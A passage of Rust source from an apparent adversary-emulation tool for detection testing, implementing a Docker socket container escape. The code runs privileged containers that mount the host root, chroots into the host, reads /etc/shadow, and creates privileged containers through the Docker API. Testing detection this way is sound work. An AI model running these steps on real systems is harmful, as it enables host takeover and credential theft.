/// is no container it is what any process of root's can do -- a successful
/// verification is logged at the elevated marker too, `[CRITICAL] Host
/// filesystem access VERIFIED` for one, so detection engineers can alert on
/// the highest-confidence post-escape signal.
pub fn log_verification(prefix: &str, result: &VerificationResult, escaped: Option<&str>) {
    for line in verification_lines(prefix, result, escaped) {
        info!("{line}");
    }
}

fn verification_lines(prefix: &str, result: &VerificationResult, escaped: Option<&str>) -> Vec<String> {
    let evidence = &result.evidence;
    if !result.verified {
        return vec![format!("[{prefix}] [UNVERIFIED] {evidence}")];
    }
    let mut lines = vec![format!("[{prefix}] [VERIFIED] {evidence}")];
    lines.extend(escaped.map(|what| format!("[{prefix}] [CRITICAL] {what} VERIFIED: {evidence}")));
    lines
}

/// `what`, in a container (for `log_verification`).
fn if_escaped<'a>(prefix: &str, what: &'a str) -> Option<&'a str> {
    detect_container_environment_with_prefix(prefix).is_container.then_some(what)
}

/// Emit a consistent verification log line for a privilege escalation technique.
/// Always emits `[VERIFIED]` or `[UNVERIFIED]`. On success, additionally emits a
/// `[CRITICAL] Privilege escalation VERIFIED` marker so SIEM rules can alert on
/// the highest-confidence post-escalation signal.
pub fn log_privesc_verification(prefix: &str, result: &VerificationResult) {
    if result.verified {
        info!("[{}] [VERIFIED] {}", prefix, result.evidence);
        info!(
            "[{}] [CRITICAL] Privilege escalation VERIFIED: {}",
            prefix, result.evidence
        );
    } else {
        info!("[{}] [UNVERIFIED] {}", prefix, result.evidence);
    }
}

/// Variant of [`log_privesc_verification`] for techniques that snapshot the
/// process EUID before running. A post-exploit `euid=0` only proves escalation
/// when the process was *not* already root at entry -- running signalbench as
/// root would otherwise emit `[CRITICAL] Privilege escalation VERIFIED` on
/// every attempt, including ones where the exploit did nothing.
pub fn log_privesc_verification_with_baseline(
    prefix: &str,
    result: &VerificationResult,
    was_root_at_entry: bool,
) {
    if result.verified && was_root_at_entry {
        info!("[{}] {}", prefix, privesc_marker(result, was_root_at_entry));
        return;
    }
    log_privesc_verification(prefix, result);
}

/// Render the EUID verification marker used in technique result messages,
/// matching what [`log_privesc_verification_with_baseline`] logs.
pub fn privesc_marker(result: &VerificationResult, was_root_at_entry: bool) -> String {
    if !result.verified {
        return format!("[UNVERIFIED] {}", result.evidence);
    }
    if was_root_at_entry {
        return format!(
            "[VERIFIED] {} (was already root -- no escalation)",
            result.evidence
        );
    }
    format!("[VERIFIED] {}", result.evidence)
}

/// Run a command with a wall-clock timeout and capture stdout/stderr.
/// Returns a `VerificationResult` whose `verified` flag is set when the
/// command exits 0 *and* the supplied `predicate` matches stdout.
pub async fn verify_command(
    prefix: &str,
    program: &str,
    args: &[&str],
    timeout_ms: u64,
    predicate: impl Fn(&str) -> bool,
) -> VerificationResult {
    debug!(
        "[{}] verify_command: {} {:?} (timeout {}ms)",
        prefix, program, args, timeout_ms
    );

    let mut command = Command::new(program);
    if enters_another_root(program) {
        command.env("PATH", OTHER_ROOT_PATH);
    }
    let result = command
        .args(args)
        .limit(Duration::from_millis(timeout_ms))
        .output()
        .await;
    let output = match result {
        Ok(out) => out,
        Err(e) if e.kind() == std::io::ErrorKind::TimedOut => {
            return VerificationResult {
                verified: false,
                evidence: format!("{} timed out after {}ms", program, timeout_ms),
            };
        }
        Err(e) => {
            return VerificationResult {
                verified: false,
                evidence: format!("{} spawn error: {}", program, e),
            };
        }
    };

    let stdout = String::from_utf8_lossy(&output.stdout).to_string();
    let stderr = String::from_utf8_lossy(&output.stderr).to_string();

    if output.status.success() && predicate(&stdout) {
        let snippet: String = stdout.lines().next().unwrap_or("").chars().take(120).collect();
        VerificationResult {
            verified: true,
            evidence: format!("{} ok: {}", program, snippet),
        }
    } else {
        let reason = if !output.status.success() {
            format!("exit={:?} stderr={}", output.status.code(), stderr.trim())
        } else {
            "predicate did not match stdout".to_string()
        };
        VerificationResult {
            verified: false,
            evidence: format!("{} failed: {}", program, reason),
        }
    }
}

/// Poll for the appearance of a path (typically a marker file written on the
/// host) at a fixed interval until either the file appears or the timeout
/// expires. The default for callers is 10 s with a 500 ms interval.
pub async fn poll_for_path(
    prefix: &str,
    path: &str,
    timeout_ms: u64,
    interval_ms: u64,
) -> VerificationResult {
    let start = std::time::Instant::now();
    let deadline = start + std::time::Duration::from_millis(timeout_ms);
    loop {
        if Path::new(path).exists() {
            let elapsed = start.elapsed().as_millis();
            return VerificationResult {
                verified: true,
                evidence: format!("marker '{}' appeared after {}ms", path, elapsed),
            };
        }
        if std::time::Instant::now() >= deadline {
            return VerificationResult {
                verified: false,
                evidence: format!("timeout after {}ms waiting for '{}'", timeout_ms, path),
            };
        }
        debug!(
            "[{}] poll_for_path: {} not present yet (elapsed {}ms)",
            prefix,
            path,
            start.elapsed().as_millis()
        );
        tokio::time::sleep(std::time::Duration::from_millis(interval_ms)).await;
    }
}

// =============================================================================
// T1611-SOCK: Docker Socket Escape
// =============================================================================

/// Remove the privileged container T1611-SOCK makes through the API, and
/// check that it is gone.
async fn remove_api_container(socket: &str) -> Result<(), String> {
    let url = "http://localhost/containers/signalbench_api_test";
    let curl = |args: &[&str]| {
        let mut c = Command::new("curl");
        c.args(["--unix-socket", socket, "-s", "-m", "10", "-o", "/dev/null", "-w", "%{http_code}"])
            .args(args);
        c
    };
    let there = |r: std::io::Result<std::process::Output>| {
        r.is_ok_and(|o| String::from_utf8_lossy(&o.stdout).trim() == "200")
    };
    if !there(curl(&[&format!("{url}/json")]).output().await) {
        return Ok(());
    }
    let _ = curl(&["-X", "DELETE", &format!("{url}?force=true")]).output().await;
    if there(curl(&[&format!("{url}/json")]).output().await) {
        return Err("container signalbench_api_test is still there".to_string());
    }
    Ok(())
}

pub struct DockerSocketEscape {}

#[async_trait]
impl AttackTechnique for DockerSocketEscape {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611-SOCK".to_string(),
            name: "Docker Socket Escape".to_string(),
            description: "Container escape via exposed Docker socket. Executes docker CLI commands (docker ps, docker images, docker info, docker pull, docker run --privileged) and Docker API calls via curl and socat. When /var/run/docker.sock is mounted inside a container, an attacker can communicate with the Docker daemon to create privileged containers, mount the host filesystem, and execute commands on the host.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "socket_path".to_string(),
                    description: "Path to Docker socket (default: /var/run/docker.sock)".to_string(),
                    required: false,
                    default: Some("/var/run/docker.sock".to_string()),
                },
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for enumeration output files".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_socket_escape".to_string()),
                },
                TechniqueParameter {
                    name: "attempt_pull".to_string(),
                    description: "Attempt to pull alpine image via docker pull".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "attempt_run".to_string(),
                    description: "Attempt privileged container run (will likely fail safely)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for: docker CLI execution (docker ps, docker images, docker info, docker pull, docker run), process access to /var/run/docker.sock, curl/socat commands to unix sockets, container creation with --privileged flag, host mount attempts (-v /:/host), Docker API calls via unix socket.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let socket_path = config
                .parameters
                .get("socket_path")
                .cloned()
                .unwrap_or_else(|| "/var/run/docker.sock".to_string());

            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_socket_escape".to_string());

            debug!("[T1611-SOCK] Starting Docker Socket Escape technique");
            debug!("[T1611-SOCK] Socket path: {}", socket_path);
            debug!("[T1611-SOCK] Output directory: {}", output_dir);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();

            // Detect container environment
            let container_env = detect_container_environment_with_prefix("T1611-SOCK");
            debug!(
                "[T1611-SOCK] Container detection: is_container={}, runtime={:?}",
                container_env.is_container, container_env.runtime
            );

            let attempt_pull = config
                .parameters
                .get("attempt_pull")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            let attempt_run = config
                .parameters
                .get("attempt_run")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            if dry_run {
                info!("[DRY RUN] Would perform Docker Socket Escape:");
                info!("[DRY RUN] - Check for socket at: {}", socket_path);
                info!("[DRY RUN] - Execute: docker version");
                info!("[DRY RUN] - Execute: docker info");
                info!("[DRY RUN] - Execute: docker ps -a");
                info!("[DRY RUN] - Execute: docker images");
                info!("[DRY RUN] - Execute: docker network ls");
                if attempt_pull {
                    info!("[DRY RUN] - Execute: docker pull alpine:latest");
                }
                if attempt_run {
                    info!("[DRY RUN] - Execute: docker run --privileged --pid=host -v /:/host alpine id");
                    info!("[DRY RUN] - Would verify host access via: docker run --rm -v /:/host alpine cat /host/etc/shadow (look for 'root:' prefix)");
                }
                info!("[DRY RUN] - Execute: curl to Docker API endpoints");
                info!("[DRY RUN] - Execute: socat to Docker socket");
                info!("[DRY RUN] - Write findings to: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform Docker socket escape".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Create output directory
            debug!("[T1611-SOCK] Creating output directory: {}", output_dir);
            let output_dir = private_output_dir("[T1611-SOCK]", &output_dir)?;
            artefacts.push(output_dir.clone());

            // Check for Docker socket
            let socket_exists = Path::new(&socket_path).exists();
            let docker_cli = crate::utils::is_command_available("docker").await;
            debug!(
                "[T1611-SOCK] Socket exists at {}: {}",
                socket_path, socket_exists
            );

            // =========================================================
            // Execute docker CLI commands for telemetry
            // =========================================================

            // 1. docker version - Basic version check
            info!("[T1611-SOCK] Executing: docker version");
            let docker_version = Command::new("docker")
                .args(["version", "--format", "json"])
                .output()
                .await;

            match docker_version {
                Ok(output) => {
                    let stdout = String::from_utf8_lossy(&output.stdout);
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    if output.status.success() {
                        findings.push("[EXEC] docker version - SUCCESS".to_string());
                        debug!("[T1611-SOCK] docker version output: {}", stdout);
                        let version_file = format!("{}/docker_version_cli.json", output_dir);
                        if let Ok(mut f) = private_file(&version_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(version_file);
                        }
                    } else {
                        findings.push(format!("[EXEC] docker version - FAILED: {}", stderr.trim()));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] docker version - ERROR: {}", e));
                }
            }

            // 2. docker info - System-wide information
            info!("[T1611-SOCK] Executing: docker info");
            let docker_info = Command::new("docker")
                .args(["info", "--format", "json"])
                .output()
                .await;

            match docker_info {
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    if output.status.success() {
                        findings.push(
                            "[EXEC] docker info - SUCCESS (system info enumerated)".to_string(),
                        );
                        let info_file = format!("{}/docker_info.json", output_dir);
                        if let Ok(mut f) = private_file(&info_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(info_file);
                        }
                    } else {
                        findings.push(format!("[EXEC] docker info - FAILED: {}", stderr.trim()));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] docker info - ERROR: {}", e));
                }
            }

            // 3. docker ps -a - List all containers
            info!("[T1611-SOCK] Executing: docker ps -a");
            let docker_ps = Command::new("docker")
                .args(["ps", "-a", "--format", "json"])
                .output()
                .await;

            match docker_ps {
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    if output.status.success() {
                        let container_count =
                            String::from_utf8_lossy(&output.stdout).lines().count();
                        findings.push(format!(
                            "[EXEC] docker ps -a - SUCCESS ({} containers)",
                            container_count
                        ));
                        let ps_file = format!("{}/docker_ps.json", output_dir);
                        if let Ok(mut f) = private_file(&ps_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(ps_file);
                        }
                    } else {
                        findings.push(format!("[EXEC] docker ps -a - FAILED: {}", stderr.trim()));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] docker ps -a - ERROR: {}", e));
                }
            }

            // 4. docker images - List all images
            info!("[T1611-SOCK] Executing: docker images");
            let docker_images = Command::new("docker")
                .args(["images", "--format", "json"])
                .output()
                .await;

            match docker_images {
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    if output.status.success() {
                        let image_count = String::from_utf8_lossy(&output.stdout).lines().count();
                        findings.push(format!(
                            "[EXEC] docker images - SUCCESS ({} images)",
                            image_count
                        ));
                        let images_file = format!("{}/docker_images.json", output_dir);
                        if let Ok(mut f) = private_file(&images_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(images_file);
                        }
                    } else {
                        findings.push(format!("[EXEC] docker images - FAILED: {}", stderr.trim()));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] docker images - ERROR: {}", e));
                }
            }

            // 5. docker network ls - List networks
            info!("[T1611-SOCK] Executing: docker network ls");
            let docker_network = Command::new("docker")
                .args(["network", "ls", "--format", "json"])
                .output()
                .await;

            match docker_network {
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    if output.status.success() {
                        findings.push("[EXEC] docker network ls - SUCCESS".to_string());
                        let network_file = format!("{}/docker_networks.json", output_dir);
                        if let Ok(mut f) = private_file(&network_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(network_file);
                        }
                    } else {
                        findings.push(format!(
                            "[EXEC] docker network ls - FAILED: {}",
                            stderr.trim()
                        ));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] docker network ls - ERROR: {}", e));
                }
            }

            // An image this run has to pull is cleanup's to remove; one the
            // host has under that name gets the name back if the pull moves it
            if (attempt_pull || attempt_run) && docker_image_present("alpine:latest").await == Some(false) {
                list_change(&mut artefacts, "docker_image:alpine:latest");
            } else if attempt_pull {
                if let Some(id) = docker_image_id(&["docker"], "alpine:latest").await {
                    list_change(&mut artefacts, format!("docker_image_was:alpine:latest={id}"));
                }
            }

            // 6. docker pull alpine:latest - Attempt to pull image
            if attempt_pull {
                info!("[T1611-SOCK] Executing: docker pull alpine:latest");
                let docker_pull = Command::new("docker")
                    .args(["pull", "alpine:latest"])
                    .limit(DOCKER_LIMIT)
                    .output()
                    .await;

                match docker_pull {
                    Ok(output) => {
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        if output.status.success() {
                            findings.push(
                                "[EXEC] docker pull alpine:latest - SUCCESS (image pulled)"
                                    .to_string(),
                            );
                        } else {
                            findings.push(format!(
                                "[EXEC] docker pull alpine:latest - FAILED: {}",
                                stderr.trim()
                            ));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] docker pull alpine:latest - ERROR: {}", e));
                    }
                }
            }

            // 7. Attempt privileged container run with host mounts
            // This is an intrusive test that creates a marker file on the host
            let host_marker_path: &str = "/tmp/signalbench_escape_marker";
            let mut host_marker_created = false;

            if attempt_run {
                // First, create a marker file on the host to prove escape capability
                info!("[T1611-SOCK] Executing: docker run --privileged -v /:/host alpine touch /host{}", host_marker_path);
                let docker_marker = Command::new("docker")
                    .args([
                        "run", "--rm",
                        "--privileged",
                        "--pid=host",
                        "--net=host",
                        "-v", "/:/host",
                        "alpine:latest",
                        "sh", "-c",
                        &format!(
                            "{} && id",
                            marker_script(&format!("/host{host_marker_path}"), "SignalBench T1611-SOCK escape marker")
                        )
                    ])
                    .limit(DOCKER_LIMIT)
                    .output()
                    .await;

                match docker_marker {
                    Ok(output) => {
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        if output.status.success() {
                            findings.push(format!(
                                "[CRITICAL] docker run --privileged - SUCCESS: {}",
                                stdout.trim()
                            ));
                            findings.push(format!(
                                "[ESCAPE] Host marker file created: {}",
                                host_marker_path
                            ));
                            findings.push(
                                "[ESCAPE] Container escape to host filesystem CONFIRMED!"
                                    .to_string(),
                            );
                            host_marker_created = true;
                            // Track the host marker file for cleanup
                            artefacts.push(host_marker_path.to_string());
                        } else {
                            findings.push(format!(
                                "[EXEC] docker run --privileged - BLOCKED: {}",
                                stderr.trim()
                            ));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] docker run --privileged - ERROR: {}", e));
                    }
                }

                // Also try with chroot to host filesystem for additional telemetry
                info!("[T1611-SOCK] Executing: docker run with chroot /host");
                let docker_chroot = Command::new("docker")
                    .args([
                        "run",
                        "--rm",
                        "--privileged",
                        "-v",
                        "/:/host",
                        // cat is looked up in the host's root, where the
                        // image's own PATH starts with /usr/local
                        "-e",
                        &format!("PATH={OTHER_ROOT_PATH}"),
                        "alpine:latest",
                        "chroot",
                        "/host",
                        "cat",
                        "/etc/hostname",
                    ])
                    .limit(DOCKER_LIMIT)
                    .output()
                    .await;

                match docker_chroot {
                    Ok(output) => {
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        if output.status.success() {
                            findings.push(format!(
                                "[CRITICAL] chroot /host - SUCCESS: hostname={}",
                                stdout.trim()
                            ));
                        } else {
                            findings
                                .push(format!("[EXEC] chroot /host - BLOCKED: {}", stderr.trim()));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] chroot /host - ERROR: {}", e));
                    }
                }

                // Verify marker file exists by reading it via another container
                if host_marker_created {
                    info!("[T1611-SOCK] Verifying host marker file via docker run cat");
                    let verify_marker = Command::new("docker")
                        .args([
                            "run",
                            "--rm",
                            "-v",
                            "/:/host:ro",
                            "alpine:latest",
                            "cat",
                            &format!("/host{}", host_marker_path),
                        ])
                        .limit(DOCKER_LIMIT)
                        .output()
                        .await;

                    if let Ok(output) = verify_marker {
                        if output.status.success() {
                            let content = String::from_utf8_lossy(&output.stdout);
                            findings.push(format!(
                                "[VERIFIED] Host marker content: {}",
                                content.trim()
                            ));
                            debug!("[T1611-SOCK] Marker file verified on host");
                        }
                    }

                    // Post-escape host access verification:
                    // Spawn a privileged sibling container that bind-mounts the
                    // host root and `cat`s /host/etc/shadow. A successful read
                    // returning a `root:` line proves we have host filesystem
                    // access, not just container-internal access.
                    info!(
                        "[T1611-SOCK] Verifying host filesystem access via docker run -v /:/host alpine cat /host/etc/shadow"
                    );
                    let mut shadow_check = verify_command(
                        "T1611-SOCK",
                        "docker",
                        &[
                            "run",
                            "--rm",
                            "-v",
                            "/:/host:ro",
                            "alpine:latest",
                            "cat",
                            "/host/etc/shadow",
                        ],
                        15_000,
                        |stdout| stdout.lines().any(|l| l.starts_with("root:")),
                    )
                    .await;
                    if shadow_check.verified {
                        // the first line of the output is root's password hash
                        shadow_check.evidence =
                            "docker ok: the host's /etc/shadow was read (contents not shown)".to_string();
                    }
                    log_verification("T1611-SOCK", &shadow_check, Some("Host filesystem access"));
                    if shadow_check.verified {
                        findings.push(
                            "[VERIFIED] Host /etc/shadow read via privileged sibling container"
                                .to_string(),
                        );
                    } else {
                        findings.push(format!(
                            "[UNVERIFIED] Host /etc/shadow read failed: {}",
                            shadow_check.evidence
                        ));
                    }
                } else {
                    // Escape primitive ran but the marker was never created
                    // on the host. Emit an explicit [UNVERIFIED] so the
                    // marker stream is consistent across runs.
                    let result = VerificationResult {
                        verified: false,
                        evidence:
                            "host marker not created by privileged sibling container - skipping host filesystem read"
                                .to_string(),
                    };
                    log_verification("T1611-SOCK", &result, None);
                    findings.push(format!("[UNVERIFIED] {}", result.evidence));
                }
            } else {
                // attempt_run=false: no escape primitive was attempted, so
                // there can be no host access. Emit [UNVERIFIED] anyway so
                // every run emits a verification marker.
                let result = VerificationResult {
                    verified: false,
                    evidence:
                        "attempt_run=false - escape primitive was not exercised, host access not attempted"
                            .to_string(),
                };
                log_verification("T1611-SOCK", &result, None);
                findings.push(format!("[UNVERIFIED] {}", result.evidence));
            }

            // 8. docker inspect self - Container introspection
            info!("[T1611-SOCK] Executing: docker inspect on running containers");
            let docker_inspect = Command::new("docker").args(["ps", "-q"]).output().await;

            if let Ok(output) = docker_inspect {
                if output.status.success() {
                    let container_ids = String::from_utf8_lossy(&output.stdout);
                    if let Some(first_id) = container_ids.lines().next() {
                        let inspect_result = Command::new("docker")
                            .args(["inspect", first_id])
                            .output()
                            .await;

                        if let Ok(inspect_output) = inspect_result {
                            if inspect_output.status.success() {
                                findings
                                    .push(format!("[EXEC] docker inspect {} - SUCCESS", first_id));
                                let inspect_file = format!("{}/docker_inspect.json", output_dir);
                                if let Ok(mut f) = private_file(&inspect_file) {
                                    let _ = f.write_all(inspect_output.stdout.as_slice());
                                    artefacts.push(inspect_file);
                                }
                            }
                        }
                    }
                }
            }

            // =========================================================
            // Docker API access via curl (if socket exists OR force mode)
            // Force mode: attempt operations regardless of pre-checks
            // Security products detect the ATTEMPT, not just success
            // =========================================================

            let force_mode = config.force;
            if socket_exists || force_mode {
                if force_mode && !socket_exists {
                    findings.push(
                        "[FORCE] Attempting Docker API calls despite socket not found".to_string(),
                    );
                    info!("[T1611-SOCK] [FORCE] Force mode - attempting API calls without socket");
                } else {
                    findings.push(format!(
                        "[CRITICAL] Docker socket accessible at: {}",
                        socket_path
                    ));
                }
                info!("[T1611-SOCK] [CRITICAL] Docker socket found - executing API calls");

                // curl to Docker API version endpoint
                debug!("[T1611-SOCK] Executing: curl --unix-socket to /version");
                let version_output = Command::new("curl")
                    .args([
                        "--unix-socket",
                        &socket_path,
                        "http://localhost/version",
                        "-s",
                        "-m",
                        "5",
                    ])
                    .output()
                    .await;

                if let Ok(output) = version_output {
                    if output.status.success() {
                        findings.push("[API] curl /version - SUCCESS".to_string());
                        let version_file = format!("{}/api_version.json", output_dir);
                        if let Ok(mut f) = private_file(&version_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(version_file);
                        }
                    }
                }

                // curl to list containers via API
                debug!("[T1611-SOCK] Executing: curl --unix-socket to /containers/json");
                let containers_output = Command::new("curl")
                    .args([
                        "--unix-socket",
                        &socket_path,
                        "http://localhost/containers/json?all=true",
                        "-s",
                        "-m",
                        "5",
                    ])
                    .output()
                    .await;

                if let Ok(output) = containers_output {
                    if output.status.success() {
                        findings.push("[API] curl /containers/json - SUCCESS".to_string());
                        let containers_file = format!("{}/api_containers.json", output_dir);
                        if let Ok(mut f) = private_file(&containers_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(containers_file);
                        }
                    }
                }

                // curl to list images via API
                debug!("[T1611-SOCK] Executing: curl --unix-socket to /images/json");
                let images_output = Command::new("curl")
                    .args([
                        "--unix-socket",
                        &socket_path,
                        "http://localhost/images/json",
                        "-s",
                        "-m",
                        "5",
                    ])
                    .output()
                    .await;

                if let Ok(output) = images_output {
                    if output.status.success() {
                        findings.push("[API] curl /images/json - SUCCESS".to_string());
                        let images_file = format!("{}/api_images.json", output_dir);
                        if let Ok(mut f) = private_file(&images_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(images_file);
                        }
                    }
                }

                // curl to get system info via API
                debug!("[T1611-SOCK] Executing: curl --unix-socket to /info");
                let info_output = Command::new("curl")
                    .args([
                        "--unix-socket",
                        &socket_path,
                        "http://localhost/info",
                        "-s",
                        "-m",
                        "5",
                    ])
                    .output()
                    .await;

                if let Ok(output) = info_output {
                    if output.status.success() {
                        findings
                            .push("[API] curl /info - SUCCESS (system info exposed)".to_string());
                        let info_file = format!("{}/api_info.json", output_dir);
                        if let Ok(mut f) = private_file(&info_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(info_file);
                        }
                    }
                }

                // =========================================================
                // Unit42 Docker API attack sequence: /containers/create and /containers/{id}/start
                // These are the specific API calls that Cortex XDR detects
                // =========================================================

                // POST /containers/create - Create a privileged container via API
                // This is the critical detection trigger from Unit42 research
                let container_config = r#"{"Image":"alpine:latest","Cmd":["/bin/sh","-c","echo SignalBench API escape test && id"],"HostConfig":{"Privileged":true,"Binds":["/:/host"],"PidMode":"host","NetworkMode":"host"}}"#;

                info!(
                    "[T1611-SOCK] Executing: curl POST /containers/create (Unit42 attack pattern)"
                );
                debug!("[T1611-SOCK] Container config: {}", container_config);
                // Removed below; cleanup makes sure of it
                artefacts.push(format!("api_container:{socket_path}"));

                let create_output = Command::new("curl")
                    .args([
                        "--unix-socket",
                        &socket_path,
                        "-X",
                        "POST",
                        "-H",
                        "Content-Type: application/json",
                        "-d",
                        container_config,
                        "http://localhost/containers/create?name=signalbench_api_test",
                        "-s",
                        "-m",
                        "10",
                    ])
                    .output()
                    .await;

                let mut created_container_id: Option<String> = None;
                match create_output {
                    Ok(output) => {
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        debug!("[T1611-SOCK] /containers/create response: {}", stdout);

                        if output.status.success() && stdout.contains("Id") {
                            findings.push("[API] curl POST /containers/create - SUCCESS (privileged container created!)".to_string());
                            findings.push(
                                "[CRITICAL] Docker API container creation - XDR detection trigger"
                                    .to_string(),
                            );
                            info!("[T1611-SOCK] [CRITICAL] Container created via Docker API");

                            // Extract container ID from response {"Id":"...","Warnings":[]}
                            if let Some(id_start) = stdout.find("\"Id\":\"") {
                                let id_slice = &stdout[id_start + 6..];
                                if let Some(id_end) = id_slice.find('\"') {
                                    let container_id = &id_slice[..id_end];
                                    created_container_id = Some(container_id.to_string());
                                    findings.push(format!(
                                        "[API] Created container ID: {}",
                                        &container_id[..12.min(container_id.len())]
                                    ));
                                    debug!("[T1611-SOCK] Extracted container ID: {}", container_id);
                                }
                            }

                            // Save create response
                            let create_file = format!("{}/api_containers_create.json", output_dir);
                            if let Ok(mut f) = private_file(&create_file) {
                                let _ = f.write_all(output.stdout.as_slice());
                                artefacts.push(create_file);
                            }
                        } else if stdout.contains("Conflict") || stdout.contains("already in use") {
                            findings.push("[API] curl POST /containers/create - container name conflict (API accessible)".to_string());
                            debug!("[T1611-SOCK] Container name conflict: {}", stdout);
                        } else {
                            findings.push(format!(
                                "[API] curl POST /containers/create - FAILED: {}",
                                if !stderr.is_empty() {
                                    stderr.trim()
                                } else {
                                    stdout.trim()
                                }
                            ));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[API] curl POST /containers/create - ERROR: {}", e));
                    }
                }

                // POST /containers/{id}/start - Start the created container
                // This is another critical detection trigger from Unit42 research
                if let Some(ref container_id) = created_container_id {
                    info!("[T1611-SOCK] Executing: curl POST /containers/{}/start (Unit42 attack pattern)", &container_id[..12.min(container_id.len())]);

                    let start_output = Command::new("curl")
                        .args([
                            "--unix-socket",
                            &socket_path,
                            "-X",
                            "POST",
                            &format!("http://localhost/containers/{}/start", container_id),
                            "-s",
                            "-m",
                            "10",
                        ])
                        .output()
                        .await;

                    match start_output {
                        Ok(output) => {
                            // 204 No Content is success for /start
                            if output.status.success() {
                                findings.push("[API] curl POST /containers/{id}/start - SUCCESS (container started!)".to_string());
                                findings.push(
                                    "[CRITICAL] Docker API container start - XDR detection trigger"
                                        .to_string(),
                                );
                                info!("[T1611-SOCK] [CRITICAL] Container started via Docker API");
                            } else {
                                let stderr = String::from_utf8_lossy(&output.stderr);
                                let stdout = String::from_utf8_lossy(&output.stdout);
                                findings.push(format!(
                                    "[API] curl POST /containers/{{id}}/start - FAILED: {}",
                                    if !stderr.is_empty() {
                                        stderr.trim()
                                    } else {
                                        stdout.trim()
                                    }
                                ));
                            }
                        }
                        Err(e) => {
                            findings.push(format!(
                                "[API] curl POST /containers/{{id}}/start - ERROR: {}",
                                e
                            ));
                        }
                    }

                    // Wait briefly for container to execute
                    tokio::time::sleep(std::time::Duration::from_millis(500)).await;

                    // GET /containers/{id}/logs - Get container output
                    info!(
                        "[T1611-SOCK] Executing: curl GET /containers/{}/logs",
                        &container_id[..12.min(container_id.len())]
                    );
                    let logs_output = Command::new("curl")
                        .args([
                            "--unix-socket",
                            &socket_path,
                            &format!(
                                "http://localhost/containers/{}/logs?stdout=true&stderr=true",
                                container_id
                            ),
                            "-s",
                            "-m",
                            "5",
                        ])
                        .output()
                        .await;

                    if let Ok(output) = logs_output {
                        if output.status.success() {
                            let logs = String::from_utf8_lossy(&output.stdout);
                            if !logs.is_empty() {
                                findings.push(format!(
                                    "[API] Container logs retrieved: {} bytes",
                                    logs.len()
                                ));
                                debug!("[T1611-SOCK] Container logs: {}", logs);
                            }
                        }
                    }

                    // DELETE /containers/{id} - Clean up the created container
                    info!(
                        "[T1611-SOCK] Executing: curl DELETE /containers/{} (cleanup)",
                        &container_id[..12.min(container_id.len())]
                    );

                    // First stop the container
                    let _ = Command::new("curl")
                        .args([
                            "--unix-socket",
                            &socket_path,
                            "-X",
                            "POST",
                            &format!("http://localhost/containers/{}/stop?t=1", container_id),
                            "-s",
                            "-m",
                            "5",
                        ])
                        .output()
                        .await;

                    // Then remove it
                    let delete_output = Command::new("curl")
                        .args([
                            "--unix-socket",
                            &socket_path,
                            "-X",
                            "DELETE",
                            &format!("http://localhost/containers/{}?force=true", container_id),
                            "-s",
                            "-m",
                            "5",
                        ])
                        .output()
                        .await;

                    if let Ok(output) = delete_output {
                        if output.status.success() {
                            findings.push("[API] Container cleanup successful".to_string());
                            debug!("[T1611-SOCK] Cleaned up API-created container");
                        }
                    }
                }

                // Also try to remove any leftover container by name
                let _ = Command::new("curl")
                    .args([
                        "--unix-socket",
                        &socket_path,
                        "-X",
                        "DELETE",
                        "http://localhost/containers/signalbench_api_test?force=true",
                        "-s",
                        "-m",
                        "5",
                    ])
                    .output()
                    .await;

                // socat to Docker socket (alternative access method)
                debug!("[T1611-SOCK] Executing: socat to Docker socket");
                let socat_output = match socat_line(&socket_path) {
